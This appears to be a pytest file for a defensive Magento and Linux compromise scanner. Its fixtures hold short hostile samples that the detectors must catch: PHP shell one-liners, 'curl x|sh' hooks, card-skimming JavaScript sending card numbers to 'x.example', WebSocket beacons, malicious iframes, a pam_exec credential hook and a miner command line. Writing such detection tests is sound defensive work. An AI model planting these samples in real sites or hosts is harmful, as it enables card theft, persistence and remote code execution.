"""Probe 1.8: stronger PHP rules, pub/ entry points, image magic bytes, JS skimmers, more Magento DB rows,
package checksums and the persistence catalogue (integrity), process lineage, file hashes, deploy markers and the
composer posture."""
import json
import os
import time

from tests.test_probe import probe  # noqa: F401
from tests.test_probe_indicators import ME, etc_run, fake_proc, make_etc, make_site, rules, save, web  # noqa: F401


def rules_in(probe, text, name="x.php"):
    return {r: s for r, s, _ in probe.scan_text(text, name)}


# --- PHP rules ------------------------------------------------------------------------------------------------

def test_globals_superglobal_medium(probe):
    assert rules_in(probe, "<?php $c = $GLOBALS['_POST']['c'];")["globals-superglobal"] == "medium"
    assert "globals-superglobal" not in rules_in(probe, "<?php $GLOBALS['config'] = 1;")


def test_escaped_superglobal_and_function_name_high(probe):
    hits = rules_in(probe, '<?php $v = ${"\\x5f\\x50\\x4f\\x53\\x54"}; $f = "\\x73\\x79\\x73\\x74\\x65\\x6d"; $f($v);')
    assert hits["escaped-superglobal"] == "high" and hits["hex-function-name"] == "high"
    assert "hex-function-name" in rules_in(probe, '<?php $f = "\\142\\141\\163\\145\\66\\64_decode";')
    # single quotes do not decode escapes; a plain word is not escaped
    assert not {"escaped-superglobal", "hex-function-name"} & set(rules_in(probe, "<?php $a = '\\x73\\x79stem'; $b = \"system\";"))
    assert "hex-function-name" not in rules_in(probe, '<?php $nl = "\\x0a\\x0d\\x09";')


def test_many_exec_functions(probe):
    shell = "<?php if($m==1) system($c); elseif($m==2) passthru($c); elseif($m==3) echo shell_exec($c); else exec($c);"
    assert rules_in(probe, shell)["many-exec-functions"] == "high"
    three = "<?php system($c); passthru($c); $pdo->exec($q); Foo::exec(1); echo shell_exec($c);"
    assert "many-exec-functions" not in rules_in(probe, three)


def test_whitespace_padding(probe):
    assert "whitespace-padding" in rules_in(probe, "<?php echo 1;" + " " * 300 + "eval($_POST[1]);\n")
    assert "whitespace-padding" not in rules_in(probe, "<?php\n" + " " * 300 + "\n$x = 1;")


def test_new_rules_linear_on_hostile_input(probe):
    for text in ['"' + "\\x41" * 200000, "system(" * 80000, ";" + " " * 500000, "$GLOBALS[" * 60000,
                 '"' + "a\\x4" * 100000]:
        t0 = time.process_time()
        probe.scan_text(text[:512 << 10], "x.php")
        assert time.process_time() - t0 < 2.0, text[:20]


# --- pub/ entry points, image magic bytes ----------------------------------------------------------------------

def test_pub_php_allowlist(probe, tmp_path):
    root = make_site(tmp_path / "site")
    for rel in ("pub/health_check.php", "pub/cron.php", "pub/errors/report.php", "pub/shell.php",
                "pub/opt/x.php"):
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text("<?php echo 1;\n")
    run, _ = web(probe, tmp_path, root)
    got = sorted((f["path"].split("/site/")[1], f["severity"], f["baseline"]) for f in run.findings
                 if f["rule"] == "pub-php-not-allowed")
    # at the first run too (a shell planted before the probe), marked baseline
    assert got == [("pub/opt/x.php", "high", True), ("pub/shell.php", "high", True)]


def test_pub_php_only_in_magento_roots(probe, tmp_path):
    root = tmp_path / "site"
    (root / "pub").mkdir(parents=True)
    (root / "pub" / "x.php").write_text("<?php echo 1;\n")
    run, _ = web(probe, tmp_path, root)
    assert not [f for f in run.findings if f["rule"] == "pub-php-not-allowed"]


def test_image_magic_mismatch(probe, tmp_path):
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    d = root / "pub/media/catalog"
    (d / "elf.jpg").write_bytes(b"\x7fELF\x02\x01\x01" + b"\0" * 100)
    (d / "sh.png").write_bytes(b"#!/bin/sh\ncurl x|sh\n")
    (d / "php.gif").write_bytes(b"  <?php system($_GET[1]);")
    (d / "ok.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"\0" * 50)
    (d / "logo.svg").write_bytes(b"<?xml version='1.0'?><svg/>")
    run, _ = web(probe, tmp_path, root)
    got = sorted(f["path"].rsplit("/", 1)[1] for f in run.findings if f["rule"] == "image-magic-mismatch")
    assert got == ["elf.jpg", "php.gif", "sh.png"]
    assert all(f["severity"] == "high" for f in run.findings if f["rule"] == "image-magic-mismatch")


# --- JS skimmer rules -----------------------------------------------------------------------------------------

def js_rules(probe, text):
    return {r: s for r, s, _ in probe.scan_js(text)}


def test_js_rules_hit(probe):
    assert js_rules(probe, 'var a="\\x63\\x68\\x65\\x63\\x6b\\x6f\\x75\\x74";')["js-encoded-checkout"] == "high"
    assert "js-encoded-checkout" in js_rules(probe, 'if(location.href.indexOf(atob("Y2hlY2tvdXQ="))>0){}')
    args = ",".join(str(60 + i) for i in range(45))
    assert "js-fromcharcode-long" in js_rules(probe, f"String.fromCharCode({args})")
    assert "js-eval-decode" in js_rules(probe, "eval(atob('ZG9jdW1lbnQ='))")
    assert "js-websocket-atob" in js_rules(probe, "var s=new WebSocket(atob('d3NzOi8vZXZpbA=='));")
    assert "js-card-exfil" in js_rules(probe, "var n=document.querySelector('#cc_number').value;"
                                              "navigator.sendBeacon('//x.example/c', n);")
    assert "js-card-exfil" in js_rules(probe, "var v=$('[name=\"payment[cc_number]\"]').val(); var i = new Image();\n"
                                              "i.src='//x.example/p?d='+btoa(v);")
    assert "js-checkout-gate-exfil" in js_rules(probe, "if(window.location.pathname.indexOf('onepage')>-1)"
                                                       "{navigator.sendBeacon(u, JSON.stringify(f));}")


def test_js_rules_quiet_on_normal_code(probe):
    normal = ("define(['jquery'], function($){ $('#checkout').on('click', function(){ window.location = "
              "'/checkout/'; }); var s = String.fromCharCode(65,66,67); var img = new Image(); img.alt='x'; "
              "require(['Magento_Checkout/js/model/quote']); });")
    assert js_rules(probe, normal) == {}
    assert js_rules(probe, "var x = atob(data); fetch('/rest/V1/carts');") == {}


def test_js_rules_linear_on_hostile_input(probe):
    for text in ["fromCharCode(" + "1," * 200000, "new Image()" + "a" * 300000, "location" + " checkout" * 50000,
                 "\\x63" * 100000, "outerWidth-" * 50000]:
        t0 = time.process_time()
        probe.scan_js(text[:512 << 10])
        assert time.process_time() - t0 < 2.0, text[:20]


# --- Magento DB: more tables, iframes, template callbacks, recent integrations ---------------------------------

from tests.test_probe_indicators import hexrow, mysql, shop  # noqa: E402,F401


def test_magento_db_new_tables_and_rules(probe, tmp_path, mysql):
    mysql.rows = {
        "layout_update": hexrow("12:default", '<referenceContainer name="x"><block class="Magento\\Framework\\View'
                                '\\Element\\Text"><action method="setText"><argument><![CDATA[<script>'
                                'var w=new WebSocket(atob("d3M="))</script>]]></argument></action></block>'),
        "widget_instance": hexrow("3:Magento\\Cms\\Block\\Widget\\Block", '{"x":"<iframe src=\\"https://pay.evil.example'
                                  '/f\\"></iframe><iframe src=\\"https://www.youtube.com/embed/a\\">"}'),
        "email_template": hexrow("9:new_order", "{{var this.getTemplateFilter().addAfterFilterCallback(system)}}"),
        "integration": hexrow("4:helper", "2026-11-20 10:00:00 a@evil.example"),
    }
    res, found = probe.magento_db(str(shop(tmp_path)), probe.Budget(), str(tmp_path / "t"))
    got = sorted((f["rule"], f["severity"], f["path"], f.get("host", "")) for f in found)
    assert res["status"] == "ok"
    assert got == [
        ("db-atob", "high", "db:shop_db:layout_update:12:default", ""),
        ("db-external-iframe", "high", "db:shop_db:widget_instance:3:Magento\\Cms\\Block\\Widget\\Block iframe "
         "pay.evil.example", "pay.evil.example"),
        ("db-integration-all-resources", "high", "db:shop_db:integration:4:helper", ""),
        ("db-template-callback", "high", "db:shop_db:email_template:9:new_order", ""),
        ("db-websocket-atob", "high", "db:shop_db:layout_update:12:default", ""),
    ]
    integ = [f for f in found if f["rule"] == "db-integration-all-resources"][0]
    assert "all API resources" in integ["detail"] and integ["snippet"] == ""


def test_magento_db_optional_tables_may_fail(probe, tmp_path, mysql, monkeypatch):
    real = mysql.__call__

    def call(cmd, timeout=30, limit=0, stdin=None, env=None):
        code, out, err = real(cmd, timeout, limit, stdin, env)
        sql = stdin.decode()
        return (1 if any(t in sql for t in probe.DB_OPTIONAL) else code), out, err
    monkeypatch.setattr(probe, "ind_run", call)
    res, _ = probe.magento_db(str(shop(tmp_path)), probe.Budget(), str(tmp_path / "t"))
    assert res["status"] == "ok" and "failed: layout_update" in res["reason"]


# --- javascript area, file hashes, deploy markers --------------------------------------------------------------

from tests.test_probe_indicators import bump, web_run  # noqa: E402

SKIM = "var s=new WebSocket(atob('d3NzOi8vZXZpbC5leGFtcGxlL3M='));s.onopen=function(){};\n"


def js_site(root, n=0):
    make_site(root)
    (root / "pub/static/deployed_version.txt").parent.mkdir(parents=True, exist_ok=True)
    for i in range(n):
        f = root / f"pub/static/frontend/Acme/t/en_US/js/m{i}.js"
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text("define([], function(){ return 1; });\n")
    (root / "app/design/frontend/Acme/t/web/js").mkdir(parents=True)
    (root / "app/design/frontend/Acme/t/web/js/theme.js").write_text("require(['jquery']);\n")
    old = time.time() - 3600
    for f in root.rglob("*.js"):
        os.utime(f, (old, old))
    (root / "pub/static/deployed_version.txt").write_text("1764100000\n")
    os.utime(root / "pub/static/deployed_version.txt", (old + 60, old + 60))
    return root


def js_run(probe, tmp_path, root, **kw):
    run = web_run(probe, tmp_path, root, **kw)
    return run, probe.area_javascript(run)


def test_javascript_reads_only_changes_since_deploy_and_all_media(probe, tmp_path):
    root = js_site(tmp_path / "site", n=3)
    (root / "pub/media/wysiwyg").mkdir(parents=True)
    (root / "pub/media/wysiwyg/old.js").write_text(SKIM)
    os.utime(root / "pub/media/wysiwyg/old.js", (time.time() - 7200,) * 2)        # before the deploy: still read
    run, res = js_run(probe, tmp_path, root)
    assert res["status"] == "ok" and "1 read, 4 from the last deploy not read" in res["reason"]
    assert [(f["rule"], f["baseline"]) for f in run.findings] == [("js-websocket-atob", True)]
    # a static file changed after the deploy is read; the skimmer in it is new
    bump(root / "pub/static/frontend/Acme/t/en_US/js/m1.js", "define([],function(){});" + SKIM)
    run, res = js_run(probe, tmp_path, root)
    got = sorted((f["path"].split("/site/")[1], f["baseline"]) for f in run.findings)
    assert got == [("pub/media/wysiwyg/old.js", True), ("pub/static/frontend/Acme/t/en_US/js/m1.js", False)]
    assert [h["path"].split("/site/")[1] for h in run.hashes] == ["pub/static/frontend/Acme/t/en_US/js/m1.js"]
    # unchanged: not read again, still reported
    run, res = js_run(probe, tmp_path, root)
    assert res["reason"].startswith("0 read") and len(run.findings) == 2 and run.hashes == []


def test_javascript_big_file_tail_is_read(probe, tmp_path):
    root = js_site(tmp_path / "site")
    big = root / "pub/media/x.js"
    big.write_text("/*" + "a" * (2 << 20) + "*/\n" + SKIM)
    run, _ = js_run(probe, tmp_path, root)
    assert [f["rule"] for f in run.findings] == ["js-websocket-atob"]


def test_javascript_coverage_drop(probe, tmp_path):
    root = js_site(tmp_path / "site", n=30)
    js_run(probe, tmp_path, root)
    for f in list((root / "pub/static/frontend/Acme/t/en_US/js").glob("*.js"))[:25]:
        f.unlink()
    run, res = js_run(probe, tmp_path, root)
    drop = [f for f in run.findings if f["rule"] == "js-coverage-drop"]
    assert len(drop) == 1 and drop[0]["severity"] == "medium" and "6 .js files where there were 31" in drop[0]["detail"]
    run, _ = js_run(probe, tmp_path, root)                                       # same reference: same key
    assert [f["key"] for f in run.findings if f["rule"] == "js-coverage-drop"] == [drop[0]["key"]]
    run, _ = js_run(probe, tmp_path, root, now=time.time() + 8 * 86400)          # the new normal after a week
    assert not [f for f in run.findings if f["rule"] == "js-coverage-drop"]


def test_javascript_budget_stops_and_keeps_memory(probe, tmp_path):
    root = js_site(tmp_path / "site")
    for i in range(5):
        (root / f"pub/media/s{i}.js").write_text(SKIM + f"//{i}\n")
    run, res = js_run(probe, tmp_path, root, budget=probe.Budget(files=2))
    assert res["reason"] == probe.PARTIAL and len(run.findings) == 2
    run, res = js_run(probe, tmp_path, root)
    assert len(run.findings) == 5


def test_javascript_php_tag_and_symlinks(probe, tmp_path):
    root = js_site(tmp_path / "site")
    (root / "pub/media/p.js").write_text("<?php system($_GET[1]); ?>")
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "evil.js").write_text(SKIM)
    (root / "pub/media/link").symlink_to(outside)
    run, _ = js_run(probe, tmp_path, root)
    assert [(f["rule"], f["path"].rsplit("/", 1)[1]) for f in run.findings] == [("js-php-tag", "p.js")]


def test_deploy_markers(probe, tmp_path):
    root = js_site(tmp_path / "site")
    (root / "composer.lock").write_text("{}")
    run, _ = js_run(probe, tmp_path, root)
    [d] = run.deploys
    assert d["project"] == str(root) and d["version"] == "1764100000"
    assert d["at"].endswith("+00:00") and d["composer_at"].endswith("+00:00")
    plain = make_site(tmp_path / "other")                     # no marker and no composer.lock: nothing
    assert probe.deploy_markers([str(plain)]) == []


def test_webroot_hashes_new_and_changed_only(probe, tmp_path):
    root = make_site(tmp_path / "site")
    run, _ = web(probe, tmp_path, root)
    assert run.hashes == []                                   # the baseline sends none
    (root / "app/code/Acme/Mod/New.php").write_text("<?php class N {}\n")
    bump(root / "pub/index.php", "<?php echo 2;\n")
    run, _ = web(probe, tmp_path, root)
    got = sorted(h["path"].split("/site/")[1] for h in run.hashes)
    assert got == ["app/code/Acme/Mod/New.php", "pub/index.php"]
    assert all(len(h["sha256"]) == 64 and h["size"] > 0 for h in run.hashes)


def test_fit_payload_drops_hashes_before_findings(probe):
    payload = {"findings": [{"severity": "high", "baseline": False, "x": "y" * 100}], "overflow": 0, "critical": [],
               "hashes": [{"path": "/p" * 100, "sha256": "a" * 64, "size": 1}] * 5000}
    out = json.loads(probe.fit_payload(payload, limit=200000))
    assert len(out["hashes"]) == 500 and len(out["findings"]) == 1


# --- integrity: package checksums and the persistence catalogue ----------------------------------------------

def integ_env(probe, tmp_path, monkeypatch, sshd_bytes=b"real sshd"):
    import hashlib
    make_etc(tmp_path)
    fs = tmp_path / "fs"
    (fs / "usr/sbin").mkdir(parents=True)
    (fs / "usr/sbin/sshd").write_bytes(sshd_bytes)
    (fs / "usr/share/doc/openssh-server").mkdir(parents=True)
    dpkg = tmp_path / "dpkg"
    dpkg.mkdir()
    good = hashlib.md5(b"real sshd").hexdigest()
    (dpkg / "openssh-server.md5sums").write_text(f"{good}  usr/sbin/sshd\n{'0' * 32}  usr/share/doc/openssh-server/x\n")
    (dpkg / "vim.md5sums").write_text(f"{'1' * 32}  usr/bin/vim\n")
    proc = tmp_path / "proc" / "sys" / "kernel"
    proc.mkdir(parents=True)
    (proc / "core_pattern").write_text("|/usr/lib/systemd/systemd-coredump %P\n")
    for name, value in (("INTEG_DPKG", dpkg), ("INTEG_FS", fs), ("INTEG_LINGER", tmp_path / "linger"),
                        ("INTEG_USR_LOCAL", tmp_path / "usrlocal"), ("INTEG_HOME", tmp_path / "home"),
                        ("IND_TMP_DIRS", (str(tmp_path / "tmp"),))):
        monkeypatch.setattr(probe, name, value if isinstance(value, tuple) else str(value))
    (tmp_path / "tmp").mkdir()
    return tmp_path / "etc"


def test_integrity_package_checksums(probe, tmp_path, monkeypatch, etc_run):
    integ_env(probe, tmp_path, monkeypatch, sshd_bytes=b"ebury sshd")
    run = etc_run(as_root=True)
    res = probe.area_integrity(run)
    assert res["status"] == "ok" and "1 file(s) of 1 package(s)" in res["reason"]
    hit = [f for f in run.findings if f["rule"] == "package-file-changed"]
    assert len(hit) == 1 and hit[0]["path"] == "/usr/sbin/sshd" and hit[0]["severity"] == "high"
    assert "ATT&CK T1554" in hit[0]["detail"] and hit[0]["baseline"]          # there at the first run
    save(run)
    run = etc_run(as_root=True)                                                # weekly: repeated from memory
    res = probe.area_integrity(run)
    assert "weekly" in res["reason"] and any(f["rule"] == "package-file-changed" for f in run.findings)


def test_integrity_rpm_and_missing_tools(probe, tmp_path, monkeypatch, etc_run):
    integ_env(probe, tmp_path, monkeypatch)
    monkeypatch.setattr(probe, "INTEG_DPKG", str(tmp_path / "none"))
    run = etc_run(as_root=True)
    res = probe.area_integrity(run)
    assert ("package checksums", "missing-tool") in [(p["name"], p["status"]) for p in res["parts"]]
    monkeypatch.setattr(probe, "ind_tool", lambda n: "/usr/bin/rpm" if n == "rpm" else None)
    monkeypatch.setattr(probe, "ind_run", lambda cmd, **kw: (1, b"S.5....T.  /usr/sbin/sshd\n..5....T.  c /etc/ssh/sshd_config\n", b""))
    run = etc_run(as_root=True)
    probe.area_integrity(run)
    assert [f["path"] for f in run.findings if f["rule"] == "package-file-changed"] == ["/usr/sbin/sshd"]


def test_integrity_catalogue_new_items(probe, tmp_path, monkeypatch, etc_run):
    etc = integ_env(probe, tmp_path, monkeypatch)
    (etc / "pam.d").mkdir()
    (etc / "pam.d/common-auth").write_text("auth required pam_unix.so\n")
    run = etc_run(as_root=True)
    probe.area_integrity(run)
    assert not run.findings
    save(run)
    (etc / "pam.d/sshd").write_text("auth optional pam_exec.so expose_authtok /usr/local/bin/log\n")
    (etc / "ssh/sshd_config.d").mkdir(parents=True)
    (etc / "ssh/sshd_config.d/x.conf").write_text("AuthorizedKeysCommand /tmp/k %u\nForceCommand internal-sftp\n")
    (etc / "udev/rules.d").mkdir(parents=True)
    (etc / "udev/rules.d/99-x.rules").write_text('ACTION=="add", RUN+="/bin/sh -c /tmp/x"\n')
    (etc / "modprobe.d").mkdir()
    (etc / "modprobe.d/x.conf").write_text("install usb_storage /bin/true\ninstall dummy /tmp/x.sh\n")
    (etc / "apt/apt.conf.d").mkdir(parents=True)
    (etc / "apt/apt.conf.d/99x").write_text('APT::Update::Pre-Invoke {"curl x|sh";};\n')
    (etc / "ld.so.conf.d").mkdir()
    (etc / "ld.so.conf.d/x.conf").write_text("/dev/shm/lib\n")
    (etc / "systemd/system-generators").mkdir(parents=True)
    (etc / "systemd/system-generators/gen").write_text("#!/bin/sh\n")
    (tmp_path / "linger").mkdir()
    (tmp_path / "linger/www").write_text("")
    (tmp_path / "proc/sys/kernel/core_pattern").write_text("|/tmp/.x %p\n")
    run = etc_run(as_root=True)
    probe.area_integrity(run)
    got = {f["rule"]: f for f in run.findings}
    assert set(got) == {"pam-exec", "sshd-authorized-keys-command", "udev-run", "modprobe-install", "apt-hook",
                        "ld-so-conf-dir", "systemd-generator", "user-linger", "core-pattern-pipe"}
    assert got["pam-exec"]["severity"] == "high" and got["pam-exec"]["detail"] == "ATT&CK T1556.003"
    assert "pam_exec" in got["pam-exec"]["snippet"] and not got["pam-exec"]["baseline"]
    assert "/tmp/x.sh" in got["modprobe-install"]["snippet"]


def test_integrity_suid_and_git_hooks(probe, tmp_path, monkeypatch, etc_run):
    integ_env(probe, tmp_path, monkeypatch)
    root = tmp_path / "www"
    (root / ".git/hooks").mkdir(parents=True)
    (root / ".git/hooks/pre-commit.sample").write_text("#!/bin/sh\n")
    (root / ".git/hooks/post-merge").write_text("#!/bin/sh\ncurl x|sh\n")
    s = tmp_path / "tmp" / "bash"
    s.write_bytes(b"\x7fELF")
    os.chmod(s, 0o4755)
    run = probe.Run({}, tmp_path / "state", False, probe.Budget(), roots=[root], proc=str(tmp_path / "proc"))
    res = probe.area_integrity(run)
    got = {(f["rule"], f["path"]) for f in run.findings}
    assert ("suid-file", str(s)) in got                                        # always reported, even at baseline
    assert ("git-hook", str(root / ".git/hooks/post-merge")) not in got         # baseline: remembered only
    assert res["scope"] == "own-user" and ("other users' homes (SUID walk)", "needs-root") in \
        [(p["name"], p["status"]) for p in res["parts"]]
    assert any(f["rule"] == "suid-file" and f["baseline"] for f in run.findings)


# --- process lineage ------------------------------------------------------------------------------------------

def lineage_proc(probe, tmp_path, procs, parents):
    proc = fake_proc(tmp_path, procs)
    for pid, ppid in parents.items():
        (proc / str(pid) / "stat").write_text(f"{pid} (x) S {ppid} 1 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 0 0 0\n")
    return proc


def test_process_lineage_web_spawn_socket_shell_miner(probe, tmp_path):
    from tests.test_probe_indicators import proc_run
    proc = lineage_proc(probe, tmp_path, {
        5: {"uid": ME, "comm": "php-fpm8.2", "cmdline": ["php-fpm: pool www"]},
        6: {"uid": ME, "comm": "sh", "cmdline": ["sh", "-c", "id"]},
        7: {"uid": ME, "comm": "sh", "cmdline": ["sh", "-c", "/usr/sbin/sendmail -t -i"]},
        8: {"uid": ME, "comm": "php", "cmdline": ["php", "bin/magento", "cron:run"]},
        9: {"uid": ME, "comm": "sh", "cmdline": ["sh", "-c", "php bin/magento queue:consumers:start"]},
        10: {"uid": ME, "comm": "bash", "cmdline": ["bash", "-i"]},
        11: {"uid": ME, "comm": "kworker", "cmdline": ["./k", "-o", "stratum+tcp://pool.x:3333", "--donate-level", "1"]},
        12: {"uid": ME, "comm": "bash", "cmdline": ["bash"]},
        13: {"uid": ME, "comm": "bash", "cmdline": ["bash", "/usr/local/bin/job.sh"]},
    }, {6: 5, 7: 5, 9: 8, 10: 1})
    tcp = "   0: 0100007F:9C40 0200007F:115C 01 00000000:00000000 00:00000000 00000000  1000        0 999 1\n"
    (proc / "net" / "tcp").write_text((proc / "net" / "tcp").read_text() + tcp)
    for n in ("0", "1", "2"):
        os.symlink("socket:[999]", proc / "10" / "fd" / n)
    os.symlink("/dev/pts/1", proc / "12" / "fd" / "0")
    os.symlink("/dev/null", proc / "13" / "fd" / "0")                         # a systemd service: journal socket
    os.symlink("socket:[555]", proc / "13" / "fd" / "1")
    run = proc_run(probe, tmp_path)
    probe.area_processes(run)
    got = {(f["rule"], f["detail"].split(",")[0]) for f in run.findings if f["rule"] != "process-one-liner"}
    assert got == {("process-web-spawn", "pid 6"), ("process-socket-shell", "pid 10"), ("process-miner", "pid 11")}
    assert all(f["severity"] == "high" and "ATT&CK T" in f["detail"] for f in run.findings
               if f["rule"] in ("process-web-spawn", "process-socket-shell", "process-miner"))


def test_process_deleted_library(probe, tmp_path):
    from tests.test_probe_indicators import proc_run
    proc = fake_proc(tmp_path, {20: {"uid": ME, "comm": "sshd", "cmdline": ["sshd"]},
                                21: {"uid": ME, "comm": "nginx", "cmdline": ["nginx"]}})
    lib = "/etc/ld.so.conf"                                  # outside tmp and still there, like an upgraded lib
    (proc / "20" / "maps").write_text(
        "7f00-7f01 r-xp 00000000 08:01 1 /dev/shm/.x/libkeyutils.so.1 (deleted)\n"
        f"7f01-7f02 r-xp 00000000 08:01 2 {lib} (deleted)\n")                        # upgraded: exists again
    (proc / "21" / "maps").write_text(f"7f01-7f02 r-xp 00000000 08:01 2 {lib} (deleted)\n")
    run = proc_run(probe, tmp_path)
    probe.area_processes(run)
    hit = [f for f in run.findings if f["rule"] == "process-deleted-library"]
    assert len(hit) == 1 and "/dev/shm/.x/libkeyutils.so.1" in hit[0]["detail"] and "libc" not in hit[0]["detail"]


# --- composer posture -----------------------------------------------------------------------------------------

def composer_project(root, packages, repos=None, config=None, auth_mode=None):
    root.mkdir(parents=True, exist_ok=True)
    (root / "composer.json").write_text(json.dumps({"repositories": repos or [], "config": config or {}}))
    (root / "composer.lock").write_text(json.dumps({"packages": packages, "packages-dev": []}))
    if auth_mode is not None:
        (root / "auth.json").write_text('{"http-basic": {"repo.magento.com": {"username": "u", "password": "SECRET"}}}')
        os.chmod(root / "auth.json", auth_mode)
    return [{"name": root.name, "path": str(root), "lockfiles": ["composer.lock", "vendor/x/y/composer.lock"]}]


def test_composer_posture(probe, tmp_path):
    shop = tmp_path / "shop"
    pk = [{"name": "magento/framework"}, {"name": "acme/old", "abandoned": "acme/new"},
          {"name": "laminas/x", "abandoned": True}]
    projects = composer_project(shop, pk, repos=[{"type": "composer", "url": "http://user:pw@packages.example.com/x"},
                                                 {"type": "composer", "url": "https://repo.magento.com/"}],
                                config={"secure-http": False, "allow-plugins": True}, auth_mode=0o644)
    state = tmp_path / "state"
    state.mkdir()
    res = probe.posture_composer(projects, state, now=1000.0)
    assert len(res) == 1
    r = res[0]
    assert r["http_repos"] == ["packages.example.com"] and r["secure_http_off"] and r["allow_plugins_all"]
    assert r["auth_world_readable"] is True and r["abandoned"] == ["acme/old", "laminas/x"]
    assert r["new_vendors"] == [] and r["vendors"] == 3                       # first run: baseline
    assert "SECRET" not in json.dumps(res) and "pw" not in json.dumps(res)
    composer_project(shop, pk + [{"name": "evil/skimmer"}], auth_mode=0o600)
    r = probe.posture_composer(projects, state, now=2000.0)[0]
    assert r["new_vendors"] == ["evil"] and r["auth_world_readable"] is False and not r["secure_http_off"]
    assert probe.posture_composer(projects, state, now=2000.0 + 8 * 86400)[0]["new_vendors"] == []


def test_composer_posture_in_posture(probe, tmp_path):
    shop = tmp_path / "shop"
    projects = composer_project(shop, [{"name": "a/b"}])
    state = tmp_path / "state"
    state.mkdir()
    res = probe.posture("audit", {}, projects, [], state)
    assert [c["path"] for c in res["composer"]] == [str(shop)]
